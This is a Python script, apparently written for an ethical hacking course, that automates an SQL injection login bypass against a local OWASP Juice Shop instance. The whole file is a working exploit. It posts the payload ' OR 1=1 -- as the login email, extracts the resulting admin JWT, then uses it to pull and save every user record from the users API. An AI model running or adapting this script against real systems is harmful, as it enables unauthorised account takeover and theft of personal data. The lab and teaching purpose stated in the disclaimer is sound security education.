#!/usr/bin/env python3
"""
AutoSQLi-JuiceShop
Author: Tang Wei Xiong (G09)
Course: CCS6324 Ethical Hacking & Penetration Testing

DISCLAIMER:
This tool is developed STRICTLY for educational purposes and
controlled lab environments such as OWASP Juice Shop.
Unauthorized use against real systems is illegal.
"""

import requests
import json
import sys
from datetime import datetime

# =========================
# CONFIGURATION
# =========================
TARGET_URL = "http://localhost:3000"
LOGIN_ENDPOINT = "/rest/user/login"
USERS_ENDPOINT = "/rest/users"

SQLI_PAYLOAD = "' OR 1=1 --"
HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json"
}

OUTPUT_DIR = "autosqli_output"

# =========================
# UTIL FUNCTIONS
# =========================
def banner():
    print("=" * 60)
    print(" AutoSQLi-JuiceShop | SQL Injection Automation Tool")
    print(" Target:", TARGET_URL)
    print(" Time:", datetime.now())
    print("=" * 60)

def save_file(filename, data):
    with open(filename, "w") as f:
        f.write(data)

def error(msg):
    print("[!] ERROR:", msg)
    sys.exit(1)

# =========================
# STEP 1: SQLi LOGIN BYPASS
# =========================
def exploit_login_sqli():
    print("[*] Attempting SQL Injection login bypass...")

    payload = {
        "email": SQLI_PAYLOAD,
        "password": "test"
    }

    try:
        response = requests.post(
            TARGET_URL + LOGIN_ENDPOINT,
            headers=HEADERS,
            json=payload,
            timeout=10
        )
    except Exception as e:
        error(str(e))

    if response.status_code != 200:
        error("Login request failed")

    data = response.json()

    if "authentication" not in data:
        error("SQL Injection failed — no authentication object")

    token = data["authentication"]["token"]
    email = data["authentication"]["umail"]

    print("[+] SQL Injection SUCCESS")
    print("[+] Logged in as:", email)
    print("[+] JWT Token extracted")

    save_file(f"{OUTPUT_DIR}/jwt_token.txt", token)
    return token

# =========================
# STEP 2: AUTHENTICATED API ACCESS
# =========================
def enumerate_users(jwt_token):
    print("[*] Enumerating users using admin token...")

    headers = {
        "Authorization": f"Bearer {jwt_token}",
        "Accept": "application/json"
    }

    response = requests.get(
        TARGET_URL + USERS_ENDPOINT,
        headers=headers
    )

    if response.status_code != 200:
        error("Failed to access /rest/users")

    users = response.json()["data"]

    print(f"[+] Retrieved {len(users)} users")
    save_file(
        f"{OUTPUT_DIR}/users_dump.json",
        json.dumps(users, indent=4)
    )

    return users

# =========================
# MAIN
# =========================
def main():
    import os
    os.makedirs(OUTPUT_DIR, exist_ok=True)

    banner()

    jwt = exploit_login_sqli()
    users = enumerate_users(jwt)

    print("\n[✓] Exploitation Complete")
    print("[✓] Files saved in:", OUTPUT_DIR)
    print("[✓] Ready for report screenshots & video demo")

if __name__ == "__main__":
    main()
